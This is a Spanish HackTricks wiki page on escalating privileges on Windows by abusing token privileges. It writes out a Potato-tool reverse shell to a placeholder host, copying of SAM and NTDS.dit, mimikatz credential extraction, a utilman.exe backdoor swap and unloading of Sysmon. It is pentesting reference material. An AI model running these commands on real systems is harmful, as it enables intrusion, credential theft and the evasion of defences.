# <span class="translation-source-anchor" id="abusing-tokens"></span>Abuso de tokens

{{#include ../../banners/hacktricks-training.md}}

## Tokens

Si **no sabes qué son los tokens de acceso de Windows** , lee esta página antes de continuar:


{{#ref}}
access-tokens.md
{{#endref}}

**Es posible que puedas escalar privilegios abusando de tokens que ya tienes.**

### SeImpersonatePrivilege

Este privilegio permite que un proceso suplante (pero no cree) un token cuando puede obtener un identificador para ese token. Se puede obtener un token con privilegios de un servicio de Windows (DCOM) induciéndolo a realizar la autenticación NTLM contra un exploit, lo que permite posteriormente ejecutar un proceso con privilegios de SYSTEM.<sup>[[2]](#references)</sup> Esta técnica puede aprovecharse con herramientas como [JuicyPotato](https://github.com/ohpe/juicy-potato), [RogueWinRM](https://github.com/antonioCoco/RogueWinRM) (que requiere que WinRM esté deshabilitado), [SweetPotato](https://github.com/CCob/SweetPotato) y [PrintSpoofer](https://github.com/itm4n/PrintSpoofer).

Una aplicación web disponible solo en la interfaz de loopback puede ser otra vía de coerción si un usuario local puede acceder a un endpoint autenticado que realiza una solicitud a una URL elegida por quien la invoca, bajo una identidad con más privilegios. Revisa la autorización del endpoint y las restricciones de URL, la identidad real del cliente saliente y su comportamiento de autenticación, y si ese cliente puede acceder a un listener controlado por el usuario con menos privilegios. Que `SeImpersonatePrivilege` esté habilitado, que haya un listener de IIS o que exista un parámetro para obtener una URL no demuestra por sí solo que haya un token privilegiado ni una vía de escalada. Mantén esta revisión en modo pasivo; no envíes solicitudes de coerción durante el reconocimiento. Consulta la documentación de Microsoft sobre [suplantación de clientes](https://learn.microsoft.com/en-us/windows/win32/secauthz/client-impersonation) y [identidad del grupo de aplicaciones de IIS](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities).

Notas actuales para operadores:

- **JuicyPotato es una herramienta obsoleta**: en Windows 10 1809+/Server 2019+, prefiere **GodPotato**, **SigmaPotato**, **PrintNotifyPotato**, **RoguePotato**, **SharpEfsPotato/EfsPotato**, o **PrintSpoofer** , según qué interfaz RPC/COM siga siendo accesible.
- Si comprometiste un servicio que se ejecuta como **`LOCAL SERVICE`** o **`NETWORK SERVICE`** y `whoami /priv` muestra un **token filtrado** sin `SeImpersonatePrivilege`/`SeAssignPrimaryTokenPrivilege`, recupera primero el **conjunto predeterminado de privilegios** de la cuenta (por ejemplo, con **FullPowers**) y luego vuelve a probar la familia Potato.<sup>[[3]](#references)</sup>
- Algunas bifurcaciones más recientes son más prácticas para los operadores que las herramientas originales. Por ejemplo, **SigmaPotato** añade ejecución por reflexión/en memoria y compatibilidad con Windows moderno, mientras que **PrintNotifyPotato** abusa del servicio COM PrintNotify y suele ser útil cuando la ruta clásica del Spooler está deshabilitada.

```cmd
FullPowers.exe -c "cmd /c whoami /priv" -z
GodPotato.exe -cmd "cmd /c whoami"
SigmaPotato.exe --revshell <ip> <port>
PrintNotifyPotato.exe whoami
```


{{#ref}}
roguepotato-and-printspoofer.md
{{#endref}}


{{#ref}}
juicypotato.md
{{#endref}}

### SeAssignPrimaryPrivilege

Es muy similar a **SeImpersonatePrivilege**: utiliza el **mismo método** para obtener un token con privilegios.\
Luego, este privilegio permite **asignar un token principal** a un proceso nuevo o suspendido. Con el token de suplantación privilegiado puedes derivar un token principal (DuplicateTokenEx).\
Con el token, puedes crear un **nuevo proceso** con «CreateProcessAsUser» o crear un proceso suspendido y **establecer el token** (en general, no puedes modificar el token principal de un proceso en ejecución).<sup>[[2]](#references)</sup>

### SeTcbPrivilege

Si has habilitado este token, puedes usar **KERB_S4U_LOGON** para obtener un **token de suplantación** para cualquier otro usuario sin conocer sus credenciales, **añadir un grupo arbitrario** (administradores) al token, establecer el **nivel de integridad** del token en «**medio**» y asignarlo al **subproceso actual** (SetThreadToken).<sup>[[2]](#references)</sup>

### SeBackupPrivilege

Este privilegio hace que el sistema **conceda acceso de lectura total** a cualquier archivo (limitado a operaciones de lectura). Se utiliza para **leer los hashes de las contraseñas de las cuentas de administrador local** del registro; a continuación, se pueden usar herramientas como «**psexec**» o «**wmiexec**» con el hash (técnica Pass-the-Hash). Sin embargo, esta técnica falla en dos casos: cuando la cuenta de administrador local está deshabilitada o cuando existe una directiva que elimina los derechos administrativos de los administradores locales que se conectan de forma remota.<sup>[[2]](#references)</sup>\
En la práctica, el flujo de trabajo integrado más fiable suele ser **VSS + `robocopy /b`**: crear o exponer una copia de sombra y luego copiar `SAM`/`SYSTEM` o `NTDS.dit` en **modo de copia de seguridad**, lo que evita las ACL de los archivos.<sup>[[4]](#references)</sup>

```cmd
:: shadow.txt
set context persistent nowriters
add volume c: alias tk
create
expose %tk% z:

:: then copy sensitive files from the snapshot
diskshadow /s shadow.txt
robocopy /b z:\Windows\System32\Config C:\temp SAM SYSTEM SECURITY
robocopy /b z:\Windows\NTDS C:\temp ntds.dit
```

Puedes **abusar de este privilegio** con:

- [https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1](https://github.com/Hackplayers/PsCabesha-tools/blob/master/Privesc/Acl-FullControl.ps1)
- [https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug](https://github.com/giuliano108/SeBackupPrivilege/tree/master/SeBackupPrivilegeCmdLets/bin/Debug)
- seguir a **IppSec** en [https://www.youtube.com/watch?v=IfCysW0Od8w\&t=2610\&ab_channel=IppSec](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610&ab_channel=IppSec)
- O, como se explica en la sección **Escalamiento de privilegios con operadores de copia de seguridad** de:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### SeRestorePrivilege

Este privilegio otorga permiso de **acceso de escritura** a cualquier archivo del sistema, independientemente de su lista de control de acceso (ACL). Abre numerosas posibilidades de escalamiento, incluida la capacidad de **modificar servicios**, realizar secuestro de DLL y configurar **depuradores** mediante las opciones de ejecución de archivos de imagen, entre otras técnicas.<sup>[[2]](#references)</sup>

### SeCreateTokenPrivilege

SeCreateTokenPrivilege es un permiso potente, especialmente útil cuando un usuario tiene la capacidad de suplantar tokens, pero también en ausencia de SeImpersonatePrivilege. Esta capacidad depende de poder suplantar un token que represente al mismo usuario y cuyo nivel de integridad no supere el del proceso actual.<sup>[[2]](#references)</sup>

**Puntos clave:**

- **Suplantación sin SeImpersonatePrivilege:** Es posible aprovechar SeCreateTokenPrivilege para la elevación de privilegios mediante la suplantación de tokens en determinadas condiciones.
- **Condiciones para la suplantación de tokens:** Para que la suplantación tenga éxito, el token de destino debe pertenecer al mismo usuario y tener un nivel de integridad menor o igual que el nivel de integridad del proceso que intenta suplantar.
- **Creación y modificación de tokens de suplantación:** Los usuarios pueden crear un token de suplantación y mejorarlo añadiendo el SID (identificador de seguridad) de un grupo con privilegios.

### SeLoadDriverPrivilege

Este privilegio permite que un proceso **cargue y descargue controladores de dispositivo** mediante la creación de una entrada del registro con valores específicos de `ImagePath` y `Type`. Dado que el acceso de escritura directo a `HKLM` (HKEY_LOCAL_MACHINE) está restringido, se puede usar `HKCU` (HKEY_CURRENT_USER) en su lugar. Sin embargo, se necesita una ruta específica para que el kernel reconozca la entrada `HKCU` como una configuración de controlador.<sup>[[2]](#references)</sup>

En la actualidad, el uso ofensivo suele recurrir a **BYOVD** (trae tu propio controlador vulnerable): cargar un controlador de kernel **firmado pero vulnerable** y luego usar sus IOCTL para deshabilitar protecciones o lograr la ejecución de código en el kernel. Ten en cuenta que, en las versiones recientes de Windows 11/Server, la **lista de bloqueo de controladores vulnerables de Microsoft** y/o **HVCI/Integridad de memoria** suelen impedir que funcionen las cadenas públicas antiguas, por lo que los ejemplos clásicos del tipo `szkg64.sys` ya no son fiables en todos los casos.

Esta ruta es `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName`, donde `<RID>` es el identificador relativo (RID) del usuario actual. En `HKCU`, debe crearse toda esta ruta y establecerse dos valores:<sup>[[2]](#references)</sup>

- `ImagePath`, que es la ruta al archivo binario que se ejecutará
- `Type`, con el valor `SERVICE_KERNEL_DRIVER` (`0x00000001`).

**Pasos a seguir:**

1. Accede a `HKCU` en lugar de `HKLM`, debido a las restricciones de acceso de escritura.
2. Crea la ruta `\Registry\User\<RID>\System\CurrentControlSet\Services\DriverName` dentro de `HKCU`, donde `<RID>` representa el identificador relativo del usuario actual.
3. Establece `ImagePath` en la ruta de ejecución del archivo binario.
4. Asigna a `Type` el valor `SERVICE_KERNEL_DRIVER` (`0x00000001`).

```python
# Example Python code to set the registry values
import winreg as reg

# Define the path and values
path = r'Software\YourPath\System\CurrentControlSet\Services\DriverName' # Adjust 'YourPath' as needed
key = reg.OpenKey(reg.HKEY_CURRENT_USER, path, 0, reg.KEY_WRITE)
reg.SetValueEx(key, "ImagePath", 0, reg.REG_SZ, "path_to_binary")
reg.SetValueEx(key, "Type", 0, reg.REG_DWORD, 0x00000001)
reg.CloseKey(key)
```

Más formas de abusar de este privilegio en [https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges#seloaddriverprivilege)

### SeTakeOwnershipPrivilege

Es similar a **SeRestorePrivilege**. Su función principal permite que un proceso **asuma la propiedad de un objeto**, evitando la necesidad de obtener acceso discrecional explícito mediante la concesión de derechos de acceso WRITE_OWNER. El proceso consiste primero en obtener la propiedad de la clave del Registro deseada para poder escribir en ella y, a continuación, modificar la DACL para habilitar las operaciones de escritura.<sup>[[2]](#references)</sup>

```bash
takeown /f 'C:\some\file.txt' #Now the file is owned by you
icacls 'C:\some\file.txt' /grant <your_username>:F #Now you have full access
# Use this with files that might contain credentials such as
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software
%WINDIR%\repair\security
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
c:\inetpub\wwwwroot\web.config
```

### SeDebugPrivilege

Este privilegio permite **depurar otros procesos**, incluso leer y escribir en su memoria. Con este privilegio, se pueden emplear diversas estrategias de inyección en memoria capaces de evadir la mayoría de las soluciones antivirus y de prevención de intrusiones en el host.<sup>[[2]](#references)</sup>

En las versiones modernas de Windows, recuerda que `SeDebugPrivilege` suele bastar para abrir **procesos SYSTEM no protegidos** y duplicar sus tokens, pero **no** garantiza que puedas acceder a **LSASS**. Si **RunAsPPL / Protección de LSA** está habilitada, los procesos no protegidos no pueden leer la memoria de LSASS ni inyectar código en él, aunque esté presente `SeDebugPrivilege`. En ese caso, roba un token de otro proceso SYSTEM no protegido por PPL o encadena la técnica con una elusión de PPL/BYOVD, en lugar de dar por hecho que `procdump` funcionará. Para ver un ejemplo completo de copia de token usando `SeDebugPrivilege` + `SeImpersonatePrivilege`, consulta [esta página](sedebug-+-seimpersonate-copy-token.md).

#### <span class="translation-source-anchor" id="dump-memory"></span>Volcar memoria

Puedes usar [ProcDump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) de la [suite SysInternals](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite) para **capturar la memoria de un proceso**. En concreto, esto puede aplicarse al proceso **Local Security Authority Subsystem Service (**[**LSASS**](https://en.wikipedia.org/wiki/Local_Security_Authority_Subsystem_Service)**)** , que se encarga de almacenar las credenciales de usuario una vez que este ha iniciado sesión correctamente en un sistema.

A continuación, puedes cargar este volcado en mimikatz para obtener contraseñas:

```
mimikatz.exe
mimikatz # log
mimikatz # sekurlsa::minidump lsass.dmp
mimikatz # sekurlsa::logonpasswords
```

Es posible que haya disponible un volcado legible de LSASS guardado previamente, aunque la cuenta actual no tenga permiso para capturar el proceso protegido en ejecución. Considera un archivo de volcado o un archivo comprimido con un nombre similar solo como una pista: verifica el acceso y el contenido, y luego evalúa si las credenciales recuperadas siguen siendo válidas y permiten acceder a un contexto con privilegios superiores. El nombre de un archivo por sí solo no demuestra que un archivo comprimido contenga un volcado ni que se puedan reutilizar las credenciales.

#### <span class="translation-source-anchor" id="rce"></span>Ejecución remota de código (RCE)

Si quieres obtener un shell de `NT SYSTEM`, puedes usar:

- [**Explotación de SeDebugPrivilege (C++)**](https://github.com/bruno-1337/SeDebugPrivilege-Exploit)
- [**Prueba de concepto de SeDebugPrivilege (C#)**](https://github.com/daem0nc0re/PrivFu/tree/main/PrivilegedOperations/SeDebugPrivilegePoC)
- [**psgetsys.ps1 (script de Powershell)**](https://raw.githubusercontent.com/decoder-it/psgetsystem/master/psgetsys.ps1)

```bash
# Get the PID of a process running as NT SYSTEM
import-module psgetsys.ps1; [MyProcess]::CreateProcessFromParent(<system_pid>,<command_to_execute>)
```

### SeManageVolumePrivilege

Este derecho (Realizar tareas de mantenimiento de volúmenes) permite realizar operaciones privilegiadas en volúmenes, pero por sí solo no garantiza un identificador legible del volumen sin formato ni acceso arbitrario a archivos. También influyen las ACL del dispositivo, el estado del token, la versión de Windows y la operación solicitada. Una operación de control de volumen permitida podría modificar las ACL del sistema de archivos; se trata de una acción que modifica el sistema y que podría afectar a todo el volumen. En un host de CA, el abuso de certificados también requiere acceso a material de clave privada utilizable, y los archivos protegidos por EFS siguen requiriendo una clave de descifrado o recuperación autorizada. Consulta los requisitos previos detallados a continuación.<sup>[[5]](#references)</sup>

Consulta las técnicas detalladas y las medidas de mitigación:

{{#ref}}
semanagevolume-perform-volume-maintenance-tasks.md
{{#endref}}

## <span class="translation-source-anchor" id="check-privileges"></span>Comprobar privilegios

```
whoami /priv
```

Los **tokens que aparecen como Deshabilitados** normalmente se pueden habilitar, por lo que a menudo puedes abusar tanto de los privilegios _Habilitados_ como de los _Deshabilitados_ .

### <span class="translation-source-anchor" id="enable-all-the-tokens"></span>Habilitar todos los tokens

Si tienes privilegios deshabilitados, puedes usar el [**script EnableAllTokenPrivs.ps1**](https://raw.githubusercontent.com/fashionproof/EnableAllTokenPrivs/master/EnableAllTokenPrivs.ps1) para habilitar todos los tokens:

```bash
.\EnableAllTokenPrivs.ps1
whoami /priv
```

O el **script** incluido en esta [**publicación**](https://www.leeholmes.com/adjusting-token-privileges-in-powershell/).

## <span class="translation-source-anchor" id="table"></span>Tabla

La guía completa de privilegios de token está en [https://github.com/gtworek/Priv2Admin](https://github.com/gtworek/Priv2Admin); el resumen de abajo solo enumera formas directas de aprovechar el privilegio para obtener una sesión de administrador o leer archivos confidenciales.<sup>[[1]](#references)</sup>

| Privilegio                  | Impacto      | Herramienta                    | Vía de ejecución                                                                                                                                                                                                                                                                                                                                     | Observaciones                                                                                                                                                                                                                                                                                                                        |
| -------------------------- | ----------- | ----------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ |
| **`SeAssignPrimaryToken`** | _**Administrador**_ | Herramienta de terceros          | _«Permitiría a un usuario suplantar tokens y escalar privilegios hasta NT SYSTEM mediante herramientas como potato.exe, rottenpotato.exe y juicypotato.exe»_                                                                                                                                                                                                      | Gracias a [Aurélien Chalot](https://twitter.com/Defte_) por la actualización. Pronto intentaré reformularlo para que se parezca más a una receta.                                                                                                                                                                                         |
| **`SeBackup`**             | **Amenaza**  | _**Comandos integrados**_ | Lee archivos confidenciales con `robocopy /b` o con herramientas de copia específicas compatibles con SeBackup.                                                                                                                                                                                                                                                                 | <p>- Ideal para `SAM`/`SYSTEM`, `SECURITY`, `NTDS.dit` y, a veces, `%WINDIR%\MEMORY.DMP`.<br><br>- `robocopy` es práctico, pero los cmdlets y las API específicos de SeBackup suelen ser más flexibles con archivos bloqueados o abiertos.</p>                                                                                                   |
| **`SeCreateToken`**        | _**Administrador**_ | Herramienta de terceros          | Crea un token arbitrario, incluidos privilegios de administrador local, con `NtCreateToken`.                                                                                                                                                                                                                                                                          |                                                                                                                                                                                                                                                                                                                                |
| **`SeDebug`**              | _**Administrador**_ | **PowerShell**          | Duplica un token SYSTEM **que no esté protegido por PPL** o vuelca la memoria de un proceso no protegido.                                                                                                                                                                                                                                                                 | <p>El volcado de LSASS suele bloquearse si RunAsPPL/LSA Protection está habilitado.</p><p>El script está disponible en [FuzzySecurity](https://github.com/FuzzySecurity/PowerShell-Suite/blob/master/Conjure-LSASS.ps1)</p>                                                                                                               |
| **`SeImpersonate`**        | _**Administrador**_ | Herramienta de terceros          | Usa la **familia Potato** o la suplantación mediante canalizaciones con nombre para iniciar un proceso como SYSTEM (`PrintSpoofer`, `RoguePotato`, `GodPotato`, `SigmaPotato`, `PrintNotifyPotato`, etc.).                                                                                                                                                                                    | <p>Más práctico desde cuentas de servicio como IIS APPPOOL, MSSQL, tareas programadas o cualquier contexto que ya tenga `SeImpersonatePrivilege`.</p>                                                                                                                                                                            |
| **`SeLoadDriver`**         | _**Administrador**_ | Herramienta de terceros          | <p>1. Cargar un controlador de kernel firmado pero vulnerable (BYOVD)<br>2. Usar los IOCTL del controlador para obtener acceso de lectura/escritura al kernel, deshabilitar herramientas de seguridad o elevar privilegios a SYSTEM<br><br>Como alternativa, se puede usar el privilegio para descargar controladores relacionados con la seguridad mediante el comando integrado `fltMC`, por ejemplo, `fltMC sysmondrv`</p>                     | <p>Los controladores públicos más antiguos, como `szkg64.sys`, se bloquean cada vez más en las versiones modernas de Windows mediante la lista de bloqueo de controladores vulnerables o HVCI.</p>                                                                                                                                                                               |
| **`SeRestore`**            | _**Administrador**_ | **PowerShell**          | <p>1. Iniciar PowerShell/ISE con el privilegio SeRestore presente.<br>2. Habilitar el privilegio con <a href="https://github.com/gtworek/PSBits/blob/master/Misc/EnableSeRestorePrivilege.ps1">Enable-SeRestorePrivilege</a>).<br>3. Cambiar el nombre de utilman.exe a utilman.old<br>4. Cambiar el nombre de cmd.exe a utilman.exe<br>5. Bloquear la consola y presionar Win+U</p> | <p>Algunos programas antivirus pueden detectar el ataque.</p><p>Un método alternativo consiste en reemplazar los binarios de servicios almacenados en «Program Files» usando el mismo privilegio</p>                                                                                                                                                            |
| **`SeTakeOwnership`**      | _**Administrador**_ | _**Comandos integrados**_ | <p>1. `takeown.exe /f "%windir%\system32"`<br>2. `icacls.exe "%windir%\system32" /grant "%username%":F`<br>3. Cambiar el nombre de cmd.exe a utilman.exe<br>4. Bloquear la consola y presionar Win+U</p>                                                                                                                                       | <p>Algunos programas antivirus pueden detectar el ataque.</p><p>Un método alternativo consiste en reemplazar los binarios de servicios almacenados en «Program Files» usando el mismo privilegio.</p>                                                                                                                                                           |
| **`SeTcb`**                | _**Administrador**_ | Herramienta de terceros          | <p>Manipular tokens para incluir derechos de administrador local. Puede requerir SeImpersonate.</p><p>Pendiente de verificación.</p>                                                                                                                                                                                                                                     |                                                                                                                                                                                                                                                                                                                                |

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [gtworek/Priv2Admin - rutas de explotación desde privilegios de Windows hasta administrador](https://github.com/gtworek/Priv2Admin)
- [2] [Abuso de privilegios de tokens para la elevación de privilegios local](https://github.com/hatRiot/token-priv/blob/master/abusing_token_eop_1.0.txt)
- [3] [itm4n – Devuélveme mis privilegios!, ¿por favor?](https://itm4n.github.io/localservice-privileges/)
- [4] [Microsoft – Robocopy (el modo de copia de seguridad `/b` omite las comprobaciones de ACL de archivos/carpetas)](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [5] [Microsoft – Realizar tareas de mantenimiento de volúmenes (SeManageVolumePrivilege)](https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/security-policy-settings/perform-volume-maintenance-tasks)
- [6] [0xdf – HTB: Certificate (SeManageVolumePrivilege → exfiltración de clave de CA → certificado dorado)](https://0xdf.gitlab.io/2025/10/04/htb-certificate.html)

{{#include ../../banners/hacktricks-training.md}}
